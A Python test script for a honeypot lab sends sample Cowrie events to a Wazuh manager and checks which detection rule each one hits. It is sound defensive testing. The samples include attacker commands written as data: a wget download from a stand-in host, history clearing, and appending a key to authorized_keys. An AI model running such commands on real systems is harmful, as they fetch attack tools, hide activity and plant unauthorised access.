"""Feeds sample events to a running Wazuh manager and checks which rule each one hits.

    python tests/check_rules.py            (from the repository folder, with the lab running)
    python tests/check_rules.py <name>     (against a manager container with another name)
"""
import json, re, subprocess, sys

PAIR = "e374a7ad447d2cf791ecae122894a51ba723901ea132e7fa16cd47c44e4a1769"
MINER = "289fd4a7a10aaf8aa313ab80cc170018fc662d0a7d034a3b92b9d3d3945b0736"


def event(eventid, ip="198.51.100.7", late="no", **more):
    return {"integration": "cowrie", "late": late, "srcip": ip, "eventid": f"cowrie.{eventid}", **more}


def command(text):
    return event("command.input", input=text)


login = {"username": "root", "password": "x"}
cases = [
    ("failed login", event("login.failed", **login), "100201"),
    ("accepted login", event("login.success", **login), "100202"),
    ("any command", command("echo test"), "100210"),
    ("system discovery", command("uname -a"), "100211"),
    ("download tool", command("wget http://198.51.100.9/a"), "100212"),
    ("covering tracks", command("history -c"), "100213"),
    ("SSH key planted", command("echo k >> ~/.ssh/authorized_keys"), "100214"),
    ("scheduled job", command("crontab -l"), "100215"),
    ("unknown file", event("session.file_upload", shasum="0" * 64), "100220"),
    ("known malware", event("session.file_upload", shasum=MINER), "100221"),
    ("repeat visitor", event("session.file_upload", shasum=PAIR), "100222"),
    ("known SSH fingerprint", event("client.kex", hassh="d00d43d15d59705b090cf74488cc2218"), "100223"),
    ("other SSH fingerprint", event("client.kex", hassh="0" * 32), "100200"),
    ("proxy attempt", event("direct-tcpip.request", dst_ip="198.51.100.9", dst_port="25"), "100230"),
]
# Ten logins from one address: fast ones hit 100203, a late backlog hits 100204.
for ip, late, rule in (("203.0.113.1", "no", "100203"), ("203.0.113.2", "yes", "100204")):
    for n in range(1, 11):
        cases.append((f"login {n} of 10, late={late}", event("login.success", ip, late, **login),
                      rule if n == 10 else "100202"))

name = sys.argv[1:]
target = ["docker", "exec", "-i", name[0]] if name else ["docker", "compose", "exec", "-T", "wazuh.manager"]
lines = "".join(json.dumps(e) + "\n" for _, e, _ in cases)
run = subprocess.run(target + ["/var/ossec/bin/wazuh-logtest"], input=lines, capture_output=True, text=True, timeout=100)
got = re.findall(r"^\s+id: '(\d+)'", run.stdout + run.stderr, re.M)
if len(got) != len(cases):
    sys.exit(f"Expected {len(cases)} results, got {len(got)}. Is the manager running?\n{run.stderr[-500:]}")
bad = 0
for (what, _, want), rule in zip(cases, got):
    bad += rule != want
    print(f"{'ok  ' if rule == want else 'FAIL'} {rule}  {what}" + ("" if rule == want else f"  (wanted {want})"))
print(f"\n{len(cases) - bad} of {len(cases)} passed")
sys.exit(bool(bad))
